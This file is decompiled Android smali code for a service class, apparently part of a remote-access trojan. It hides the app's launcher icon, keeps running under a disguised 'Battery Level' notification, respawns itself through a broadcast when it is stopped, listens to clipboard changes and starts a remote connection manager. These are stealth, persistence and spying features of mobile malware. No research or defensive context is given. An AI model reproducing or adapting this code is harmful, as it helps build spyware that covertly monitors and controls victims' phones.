.class public Lcom/remote/app/MainService;
.super Landroid/app/Service;
.source "MainService.java"


# static fields
.field static final synthetic $assertionsDisabled:Z

.field private static contextOfApplication:Landroid/content/Context;


# direct methods
.method static constructor <clinit>()V
    .locals 0

    .line 25
    return-void
.end method

.method public constructor <init>()V
    .locals 0

    .line 25
    invoke-direct {p0}, Landroid/app/Service;-><init>()V

    return-void
.end method

.method public static getContextOfApplication()Landroid/content/Context;
    .locals 1

    .line 206
    sget-object v0, Lcom/remote/app/MainService;->contextOfApplication:Landroid/content/Context;

    return-object v0
.end method

.method private startMyOwnForeground()V
    .locals 8

    .line 132
    const-string v0, "example.permanence"

    .line 133
    .local v0, "NOTIFICATION_CHANNEL_ID":Ljava/lang/String;
    const-string v1, "Battery Level Service"

    .line 134
    .local v1, "channelName":Ljava/lang/String;
    new-instance v2, Landroid/app/NotificationChannel;

    const/4 v3, 0x0

    invoke-direct {v2, v0, v1, v3}, Landroid/app/NotificationChannel;-><init>(Ljava/lang/String;Ljava/lang/CharSequence;I)V

    .line 135
    .local v2, "chan":Landroid/app/NotificationChannel;
    const v4, -0xffff01

    invoke-virtual {v2, v4}, Landroid/app/NotificationChannel;->setLightColor(I)V

    .line 136
    invoke-virtual {v2, v3}, Landroid/app/NotificationChannel;->setLockscreenVisibility(I)V

    .line 138
    const-string v3, "notification"

    invoke-virtual {p0, v3}, Lcom/remote/app/MainService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v3

    check-cast v3, Landroid/app/NotificationManager;

    .line 139
    .local v3, "manager":Landroid/app/NotificationManager;
    if-eqz v3, :cond_0

    .line 140
    invoke-virtual {v3, v2}, Landroid/app/NotificationManager;->createNotificationChannel(Landroid/app/NotificationChannel;)V

    .line 142
    new-instance v4, Landroidx/core/app/NotificationCompat$Builder;

    invoke-direct {v4, p0, v0}, Landroidx/core/app/NotificationCompat$Builder;-><init>(Landroid/content/Context;Ljava/lang/String;)V

    .line 143
    .local v4, "notificationBuilder":Landroidx/core/app/NotificationCompat$Builder;
    const/4 v5, 0x1

    invoke-virtual {v4, v5}, Landroidx/core/app/NotificationCompat$Builder;->setOngoing(Z)Landroidx/core/app/NotificationCompat$Builder;

    move-result-object v6

    .line 144
    const-string v7, "Battery Level"

    invoke-virtual {v6, v7}, Landroidx/core/app/NotificationCompat$Builder;->setContentTitle(Ljava/lang/CharSequence;)Landroidx/core/app/NotificationCompat$Builder;

    move-result-object v6

    .line 145
    invoke-virtual {v6, v5}, Landroidx/core/app/NotificationCompat$Builder;->setPriority(I)Landroidx/core/app/NotificationCompat$Builder;

    move-result-object v6

    .line 146
    const-string v7, "service"

    invoke-virtual {v6, v7}, Landroidx/core/app/NotificationCompat$Builder;->setCategory(Ljava/lang/String;)Landroidx/core/app/NotificationCompat$Builder;

    move-result-object v6

    .line 147
    invoke-virtual {v6}, Landroidx/core/app/NotificationCompat$Builder;->build()Landroid/app/Notification;

    move-result-object v6

    .line 148
    .local v6, "notification":Landroid/app/Notification;
    invoke-virtual {p0, v5, v6}, Lcom/remote/app/MainService;->startForeground(ILandroid/app/Notification;)V

    .line 149
    return-void

    .line 139
    .end local v4    # "notificationBuilder":Landroidx/core/app/NotificationCompat$Builder;
    .end local v6    # "notification":Landroid/app/Notification;
    :cond_0
    new-instance v4, Ljava/lang/AssertionError;

    invoke-direct {v4}, Ljava/lang/AssertionError;-><init>()V

    throw v4
.end method


# virtual methods
.method public onBind(Landroid/content/Intent;)Landroid/os/IBinder;
    .locals 1
    .param p1, "intent"    # Landroid/content/Intent;

    .line 201
    const/4 v0, 0x0

    return-object v0
.end method

.method public onCreate()V
    .locals 4

    .line 118
    invoke-super {p0}, Landroid/app/Service;->onCreate()V

    .line 120
    invoke-virtual {p0}, Lcom/remote/app/MainService;->getPackageManager()Landroid/content/pm/PackageManager;

    move-result-object v0

    .line 121
    .local v0, "pkg":Landroid/content/pm/PackageManager;
    new-instance v1, Landroid/content/ComponentName;

    const-class v2, Lcom/remote/app/MainActivity;

    invoke-direct {v1, p0, v2}, Landroid/content/ComponentName;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    const/4 v2, 0x2

    const/4 v3, 0x1

    invoke-virtual {v0, v1, v2, v3}, Landroid/content/pm/PackageManager;->setComponentEnabledSetting(Landroid/content/ComponentName;II)V

    .line 123
    sget v1, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v2, 0x1a

    if-le v1, v2, :cond_0

    .line 124
    invoke-direct {p0}, Lcom/remote/app/MainService;->startMyOwnForeground()V

    goto :goto_0

    .line 126
    :cond_0
    new-instance v1, Landroid/app/Notification;

    invoke-direct {v1}, Landroid/app/Notification;-><init>()V

    invoke-virtual {p0, v3, v1}, Lcom/remote/app/MainService;->startForeground(ILandroid/app/Notification;)V

    .line 127
    :goto_0
    return-void
.end method

.method public onDestroy()V
    .locals 2

    .line 191
    invoke-super {p0}, Landroid/app/Service;->onDestroy()V

    .line 193
    new-instance v0, Landroid/content/Intent;

    const-string v1, "respawnService"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, v0}, Lcom/remote/app/MainService;->sendBroadcast(Landroid/content/Intent;)V

    .line 194
    return-void
.end method

.method public onStartCommand(Landroid/content/Intent;II)I
    .locals 3
    .param p1, "intent"    # Landroid/content/Intent;
    .param p2, "flags"    # I
    .param p3, "startId"    # I

    .line 154
    invoke-super {p0, p1, p2, p3}, Landroid/app/Service;->onStartCommand(Landroid/content/Intent;II)I

    .line 159
    new-instance v0, Lcom/remote/app/MainService$1;

    invoke-direct {v0, p0}, Lcom/remote/app/MainService$1;-><init>(Lcom/remote/app/MainService;)V

    .line 180
    .local v0, "mPrimaryChangeListener":Landroid/content/ClipboardManager$OnPrimaryClipChangedListener;
    const-string v1, "clipboard"

    invoke-virtual {p0, v1}, Lcom/remote/app/MainService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v1

    check-cast v1, Landroid/content/ClipboardManager;

    .line 181
    .local v1, "clipboardManager":Landroid/content/ClipboardManager;
    invoke-virtual {v1, v0}, Landroid/content/ClipboardManager;->addPrimaryClipChangedListener(Landroid/content/ClipboardManager$OnPrimaryClipChangedListener;)V

    .line 184
    sput-object p0, Lcom/remote/app/MainService;->contextOfApplication:Landroid/content/Context;

    .line 185
    invoke-static {p0}, Lcom/remote/app/ConnectionManager;->startAsync(Landroid/content/Context;)V

    .line 186
    const/4 v2, 0x1

    return v2
.end method
